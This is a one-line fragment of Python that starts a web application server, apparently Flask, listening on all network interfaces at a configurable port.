    app.run(host="0.0.0.0", port=port)
